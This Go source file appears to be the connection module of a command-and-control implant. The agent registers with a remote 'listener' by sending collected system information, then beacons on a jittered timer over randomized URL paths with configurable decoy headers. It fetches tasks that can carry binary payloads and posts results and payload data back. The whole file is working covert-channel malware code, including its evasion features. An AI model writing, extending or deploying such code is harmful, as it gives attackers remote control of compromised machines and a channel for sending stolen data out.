package connection

import (
	"bytes"
	"encoding/json"
	"errors"
	"eula/debug"
	"eula/info"
	"fmt"
	"io"
	"math/rand/v2"
	"mime"
	"mime/multipart"
	"net"
	"net/http"
	"net/textproto"
	"strconv"
	"strings"
	"time"
)

const defaultHTTPTimeout = 30 * time.Second

type registrationResponse struct {
	AgentID string `json:"agent_id"`
}

type Connection struct {
	remoteHost           string
	remotePort           int
	sleepTime            float64
	sleepTimeJitter      float64
	tasksUrlPaths        []string
	resultsUrlPaths      []string
	registrationUrlPaths []string
	extraHeaders         map[string]string
	listenerBaseUrl      string
	agentID              string
	httpClient           *http.Client
}

func SleepRandom(sleepTime, sleepTimeJitter float64) {
	jitterRange := sleepTime * sleepTimeJitter
	randomJitter := (rand.Float64()*2 - 1) * jitterRange
	timeToSleep := sleepTime + randomJitter
	if timeToSleep <= 0 {
		return
	}
	time.Sleep(time.Duration(timeToSleep * float64(time.Second)))
}

func NewConnection(
	remoteHost string,
	remotePort int,
	sleepTime float64,
	sleepTimeJitter float64,
	tasksUrlPaths []string,
	resultsUrlPaths []string,
	registrationUrlPaths []string,
	extraHeaders map[string]string,
) *Connection {
	host := strings.TrimPrefix(strings.TrimSuffix(remoteHost, "]"), "[")
	baseURL := "http://" + net.JoinHostPort(host, strconv.Itoa(remotePort))
	return &Connection{
		remoteHost:           remoteHost,
		remotePort:           remotePort,
		sleepTime:            sleepTime,
		sleepTimeJitter:      sleepTimeJitter,
		tasksUrlPaths:        tasksUrlPaths,
		resultsUrlPaths:      resultsUrlPaths,
		registrationUrlPaths: registrationUrlPaths,
		extraHeaders:         extraHeaders,
		listenerBaseUrl:      baseURL,
		httpClient:           &http.Client{Timeout: defaultHTTPTimeout},
	}
}

func (c *Connection) SleepTime() float64 {
	return c.sleepTime
}

func (c *Connection) SleepTimeJitter() float64 {
	return c.sleepTimeJitter
}

func (c *Connection) SetSleepTiming(duration, jitter float64) {
	c.sleepTime = duration
	c.sleepTimeJitter = jitter
}

func (c *Connection) Sleep() {
	SleepRandom(c.sleepTime, c.sleepTimeJitter)
}

func (c *Connection) applyExtraHeaders(req *http.Request) {
	for key, value := range c.extraHeaders {
		req.Header.Set(key, value)
	}
}

func (c *Connection) RegisterWithListener(agentData info.SystemInfo) (string, error) {
	jsonData, err := json.Marshal(agentData)
	if err != nil {
		return "", err
	}

	url := c.listenerBaseUrl + c.registrationUrlPaths[rand.IntN(len(c.registrationUrlPaths))]
	req, err := http.NewRequest(http.MethodPost, url, bytes.NewReader(jsonData))
	if err != nil {
		return "", err
	}

	c.applyExtraHeaders(req)
	req.Header.Set("Content-Type", "application/json")

	resp, err := c.httpClient.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		return "", &HTTPError{
			StatusCode: resp.StatusCode,
			Status:     resp.Status,
			URL:        url,
		}
	}

	var regResp registrationResponse
	if err := json.NewDecoder(resp.Body).Decode(&regResp); err != nil {
		return "", err
	}

	c.agentID = regResp.AgentID
	return regResp.AgentID, nil
}

func parseTaskMessageResponse(resp *http.Response) (any, error) {
	mediaType, params, err := mime.ParseMediaType(resp.Header.Get("Content-Type"))
	if err != nil {
		return nil, fmt.Errorf("invalid Content-Type header: %w", err)
	}

	var rawJSON []byte
	var payload []byte

	switch {
	case mediaType == "application/json":
		rawJSON, err = io.ReadAll(resp.Body)
		if err != nil {
			return nil, err
		}
	case strings.HasPrefix(mediaType, "multipart/"):
		boundary := params["boundary"]
		if boundary == "" {
			return nil, errors.New("multipart response missing boundary")
		}
		reader := multipart.NewReader(resp.Body, boundary)
		for {
			part, partErr := reader.NextPart()
			if errors.Is(partErr, io.EOF) {
				break
			}
			if partErr != nil {
				return nil, partErr
			}
			partData, readErr := io.ReadAll(part)
			part.Close()
			if readErr != nil {
				return nil, readErr
			}
			switch part.FormName() {
			case "json":
				rawJSON = partData
			case "payload":
				payload = partData
			default:
				return nil, fmt.Errorf("unexpected multipart part name: %q", part.FormName())
			}
		}
		if rawJSON == nil {
			return nil, errors.New("multipart response missing 'json' part")
		}
	default:
		return nil, fmt.Errorf("unexpected content type: %s", mediaType)
	}

	var rawMap map[string]json.RawMessage
	if err := json.Unmarshal(rawJSON, &rawMap); err != nil {
		return nil, err
	}

	debug.LogDebug("GET %s", string(rawJSON))

	_, hasCommand := rawMap["command"]
	_, hasArguments := rawMap["arguments"]
	if hasCommand && hasArguments {
		var launch TaskLaunchMessage
		if err := json.Unmarshal(rawJSON, &launch); err != nil {
			return nil, err
		}
		if launch.Arguments == nil {
			launch.Arguments = map[string]any{}
		}
		if launch.Data == nil {
			launch.Data = map[string]any{}
		}
		launch.Payload = payload
		return launch, nil
	}

	var input TaskInputMessage
	if err := json.Unmarshal(rawJSON, &input); err != nil {
		return nil, err
	}
	if input.Data == nil {
		input.Data = map[string]any{}
	}
	input.Payload = payload
	return input, nil
}

func (c *Connection) getTaskMessageFromListener() (any, error) {
	if c.agentID == "" {
		return nil, errors.New("agent not registered with listener")
	}

	for {
		url := c.listenerBaseUrl + c.tasksUrlPaths[rand.IntN(len(c.tasksUrlPaths))]
		req, err := http.NewRequest(http.MethodGet, url, nil)
		if err != nil {
			return nil, err
		}
		c.applyExtraHeaders(req)
		// Set Cookie after extraHeaders so a decoy Cookie header cannot overwrite the agent ID.
		req.Header.Set("Cookie", c.agentID)

		resp, err := c.httpClient.Do(req)
		if err != nil {
			return nil, err
		}

		if resp.StatusCode >= 400 {
			resp.Body.Close()
			return nil, &HTTPError{
				StatusCode: resp.StatusCode,
				Status:     resp.Status,
				URL:        url,
			}
		}

		if resp.StatusCode != http.StatusOK {
			io.Copy(io.Discard, resp.Body)
			resp.Body.Close()
			c.Sleep()
			continue
		}

		msg, parseErr := parseTaskMessageResponse(resp)
		resp.Body.Close()
		if parseErr != nil {
			return nil, parseErr
		}
		return msg, nil
	}
}

func (c *Connection) GetTaskLaunchMessageFromListener() (TaskLaunchMessage, error) {
	for {
		msg, err := c.getTaskMessageFromListener()
		if err != nil {
			return TaskLaunchMessage{}, err
		}
		if launch, ok := msg.(TaskLaunchMessage); ok {
			return launch, nil
		}
		if input, ok := msg.(TaskInputMessage); ok {
			debug.LogWarn("ignoring stray TaskInputMessage for task %s while waiting for launch", input.TaskID)
		}
	}
}

func (c *Connection) GetTaskInputMessageFromListener(expectedTaskID string) (TaskInputMessage, error) {
	for {
		msg, err := c.getTaskMessageFromListener()
		if err != nil {
			return TaskInputMessage{}, err
		}
		if launch, ok := msg.(TaskLaunchMessage); ok {
			return TaskInputMessage{}, &TaskPreemptedError{Launch: launch}
		}
		input := msg.(TaskInputMessage)
		if expectedTaskID != "" && input.TaskID != expectedTaskID {
			debug.LogWarn("ignoring stray TaskInputMessage for task %s while running %s", input.TaskID, expectedTaskID)
			continue
		}
		return input, nil
	}
}

func (c *Connection) PostTaskMessageToListener(
	taskID string,
	success bool,
	message string,
	data map[string]any,
	payload []byte,
) error {
	if c.agentID == "" {
		return errors.New("agent not registered with listener")
	}
	if data == nil {
		data = map[string]any{}
	}

	output := TaskOutputMessage{
		TaskID:  taskID,
		Success: success,
		Message: message,
		Data:    data,
	}
	jsonBytes, err := json.Marshal(output)
	if err != nil {
		return err
	}

	var body bytes.Buffer
	var contentType string
	if payload != nil {
		writer := multipart.NewWriter(&body)

		jsonHeader := make(textproto.MIMEHeader)
		jsonHeader.Set("Content-Disposition", `form-data; name="json"`)
		jsonHeader.Set("Content-Type", "application/json")
		jsonPart, err := writer.CreatePart(jsonHeader)
		if err != nil {
			return err
		}
		if _, err := jsonPart.Write(jsonBytes); err != nil {
			return err
		}

		payloadHeader := make(textproto.MIMEHeader)
		payloadHeader.Set("Content-Disposition", `form-data; name="payload"`)
		payloadHeader.Set("Content-Type", "application/octet-stream")
		payloadPart, err := writer.CreatePart(payloadHeader)
		if err != nil {
			return err
		}
		if _, err := payloadPart.Write(payload); err != nil {
			return err
		}

		if err := writer.Close(); err != nil {
			return err
		}
		contentType = writer.FormDataContentType()
	} else {
		body.Write(jsonBytes)
		contentType = "application/json"
	}

	url := c.listenerBaseUrl + c.resultsUrlPaths[rand.IntN(len(c.resultsUrlPaths))]
	req, err := http.NewRequest(http.MethodPost, url, &body)
	if err != nil {
		return err
	}

	c.applyExtraHeaders(req)
	req.Header.Set("Cookie", c.agentID)
	req.Header.Set("Content-Type", contentType)

	resp, err := c.httpClient.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	io.Copy(io.Discard, resp.Body)

	if resp.StatusCode >= 400 {
		return &HTTPError{
			StatusCode: resp.StatusCode,
			Status:     resp.Status,
			URL:        url,
		}
	}

	debug.LogDebug("POST %s (%d payload byte(s))", string(jsonBytes), len(payload))
	return nil
}
